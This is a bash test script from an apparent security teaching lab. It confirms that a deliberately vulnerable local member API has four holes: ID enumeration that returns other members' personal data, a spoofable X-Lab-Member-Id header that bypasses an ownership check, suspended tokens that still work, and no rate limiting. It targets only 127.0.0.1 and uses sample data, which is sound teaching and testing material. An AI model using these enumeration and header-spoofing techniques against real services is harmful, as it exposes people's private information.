#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの穴が実際に開いていることを確かめる。
# 送り先は 127.0.0.1 だけ。1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

PORT="${LAB_GATEWAY_PORT:-18140}"
BASE="http://127.0.0.1:${PORT}"

# 教材用の固定トークン（db/init.sql の見本。実在の認証情報ではない）
TOKEN_M01="labtok-m01-4f9a1c7e2b6d"
TOKEN_M03="labtok-m03-b62c7d41e0a9"
TOKEN_M12="labtok-m12-0e7b3f95c2d8"

TMP_BODY="$(mktemp)"
TMP_LIST="$(mktemp)"
trap 'rm -f "$TMP_BODY" "$TMP_LIST"' EXIT

echo "=== [0] Readiness check (${BASE}/ready) ==="
READY_OK=0
for i in $(seq 1 30); do
  CODE="$(curl -s --max-time 5 -o "$TMP_BODY" -w '%{http_code}' "${BASE}/ready" || true)"
  if [ "$CODE" = "200" ]; then
    READY_OK=1
    break
  fi
  sleep 1
done
if [ "$READY_OK" != "1" ]; then
  echo "ERROR: API/DB readiness check failed on port ${PORT}" >&2
  exit 1
fi
# 同じポートで別のサービスが動いていないか（lab）と、どのブランチの構成か（mode）を確かめる。
# 中身の検査は python3 -I（PYTHON* の環境変数を読まない）で、assert を使わずに行う。
python3 -I - "$TMP_BODY" <<'PY'
import json, sys
try:
    data = json.loads(open(sys.argv[1], encoding="utf-8").read())
except ValueError:
    data = None
if not isinstance(data, dict) or data.get("lab") != "lab-member-api":
    print(f"ERROR: the port answers, but it is not this lab (/ready returned {data!r})", file=sys.stderr)
    sys.exit(1)
if data.get("mode") != "vulnerable":
    # 自分で直したあとの確認に流すこともあるので止めはしない。別ブランチの構成が残っているときの手がかりとして出す
    print(f"WARNING: /ready reports mode={data.get('mode')!r} (main expects 'vulnerable'). "
          "If you did not change it yourself, another branch's stack may still be running (docker compose down -v).", file=sys.stderr)
PY
echo "READY: HTTP 200"
echo ""

# assert_case <見出し> <期待するHTTP状態> <中身の確かめ方> <パス> [curl に足す引数...]
assert_case() {
  local label="$1"
  local expected_code="$2"
  local py_check="$3"
  local path="$4"
  shift 4

  local got_code
  got_code="$(curl -sS -o "$TMP_BODY" -w '%{http_code}' "$@" "${BASE}${path}")"
  echo "=== ${label} ==="
  cat "$TMP_BODY"
  echo ""
  echo "HTTP_STATUS:${got_code}"
  if [ "$got_code" != "$expected_code" ]; then
    echo "ASSERTION FAILED (${label}): expected HTTP ${expected_code}, got ${got_code}" >&2
    exit 1
  fi
  python3 -I - "$TMP_BODY" "$py_check" <<'PY'
import json, sys

def check(cond, detail):
    # PYTHONOPTIMIZE で消えないよう、assert ではなく明示的に終了コード 1 で止める
    if not cond:
        print(f"ASSERTION FAILED (body): {detail}", file=sys.stderr)
        sys.exit(1)

raw = open(sys.argv[1], encoding="utf-8").read()
try:
    data = json.loads(raw)
except ValueError:
    check(False, f"response is not JSON: {raw[:200]!r}")
mode = sys.argv[2]
if mode == "me_1":
    check(isinstance(data, dict) and data.get("member_id") == 1 and data.get("full_name") == "山田 太郎"
          and data.get("phone") == "090-0000-0001", data)
elif mode == "unauthenticated":
    check(data == {"detail": "認証が必要です"}, data)
elif mode == "other_profile_2":
    check(isinstance(data, dict) and data.get("member_id") == 2 and data.get("full_name") == "佐藤 花子", data)
    check(data.get("phone") == "090-0000-0002" and data.get("address") == "東京都サンプル区2-2-2", data)
elif mode == "contact_denied":
    check(data == {"detail": "本人の情報だけを取得できます"}, data)
elif mode == "other_contact_2":
    check(data == {
        "member_id": 2,
        "phone": "090-0000-0002",
        "email": "member02@example.com",
        "address": "東京都サンプル区2-2-2",
    }, data)
elif mode == "suspended_me_12":
    check(isinstance(data, dict) and data.get("member_id") == 12 and data.get("phone") == "090-0000-0012", data)
else:
    check(False, f"unknown mode: {mode}")
PY
  echo ""
}

assert_case "[1] 正常：会員1のトークンで自分の情報（/api/v1/me）を取得 -> 200" \
  "200" "me_1" "/api/v1/me" \
  -H "Authorization: Bearer ${TOKEN_M01}"

assert_case "[2] 認証なしで会員2の情報を要求 -> 401（認証そのものは働いている）" \
  "401" "unauthenticated" "/api/v1/members/2"

assert_case "[3] 穴1：会員1のトークンで会員2の ID を指定 -> 200 で会員2の情報が返る" \
  "200" "other_profile_2" "/api/v1/members/2" \
  -H "Authorization: Bearer ${TOKEN_M01}"

echo "=== [4] 穴1の広がり：会員1のトークンのまま ID を 1 から 12 まで順に指定 -> 12件すべて取得できる ==="
: > "$TMP_LIST"
for id in $(seq 1 12); do
  CODE="$(curl -sS -o "$TMP_BODY" -w '%{http_code}' -H "Authorization: Bearer ${TOKEN_M01}" "${BASE}/api/v1/members/${id}")"
  if [ "$CODE" != "200" ]; then
    echo "ASSERTION FAILED ([4]): member_id=${id} expected HTTP 200, got ${CODE}" >&2
    exit 1
  fi
  cat "$TMP_BODY" >> "$TMP_LIST"
  echo "" >> "$TMP_LIST"
done
python3 -I - "$TMP_LIST" <<'PY'
import json, sys
rows = [json.loads(line) for line in open(sys.argv[1], encoding="utf-8") if line.strip()]
ids = [r["member_id"] for r in rows]
phones = {r["phone"] for r in rows}
if ids != list(range(1, 13)):
    print(f"ASSERTION FAILED ([4]): member_id {ids}", file=sys.stderr)
    sys.exit(1)
if len(phones) != 12 or not all(p.startswith("090-0000-00") for p in phones):
    print(f"ASSERTION FAILED ([4]): phones {phones}", file=sys.stderr)
    sys.exit(1)
print(f"FETCHED_MEMBERS:{len(rows)} (member_id {ids[0]}..{ids[-1]})")
print(f"DISTINCT_PHONES:{len(phones)}")
PY
echo ""

assert_case "[5a] 穴2の前提：会員1のトークンで会員2の連絡先を要求（X-Lab-Member-Id: 1） -> 403（確認はある）" \
  "403" "contact_denied" "/api/v1/members/2/contact" \
  -H "Authorization: Bearer ${TOKEN_M01}" -H "X-Lab-Member-Id: 1"

assert_case "[5b] 穴2：同じトークンのまま X-Lab-Member-Id を 2 に書き換える -> 200 で会員2の連絡先が返る" \
  "200" "other_contact_2" "/api/v1/members/2/contact" \
  -H "Authorization: Bearer ${TOKEN_M01}" -H "X-Lab-Member-Id: 2"

assert_case "[6] 穴3：停止済み（suspended）の会員12のトークンで /api/v1/me -> 200（停止が API に効いていない）" \
  "200" "suspended_me_12" "/api/v1/me" \
  -H "Authorization: Bearer ${TOKEN_M12}"

echo "=== [7] 穴4：会員3のトークンで60回続けて要求 -> 60回とも 200（回数の制限が無い） ==="
curl -sS -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer ${TOKEN_M03}" \
  "${BASE}/api/v1/me?n=[1-60]" > "$TMP_LIST"
COUNT_ALL="$(grep -c . "$TMP_LIST" || true)"
COUNT_200="$(grep -c '^200$' "$TMP_LIST" || true)"
COUNT_429="$(grep -c '^429$' "$TMP_LIST" || true)"
echo "REQUESTS:${COUNT_ALL} HTTP_200:${COUNT_200} HTTP_429:${COUNT_429}"
if [ "$COUNT_ALL" != "60" ] || [ "$COUNT_200" != "60" ]; then
  echo "ASSERTION FAILED ([7]): expected 60 requests all HTTP 200, got ${COUNT_200}/${COUNT_ALL}" >&2
  exit 1
fi
echo ""

echo "ALL REPRODUCTION CHECKS PASSED"
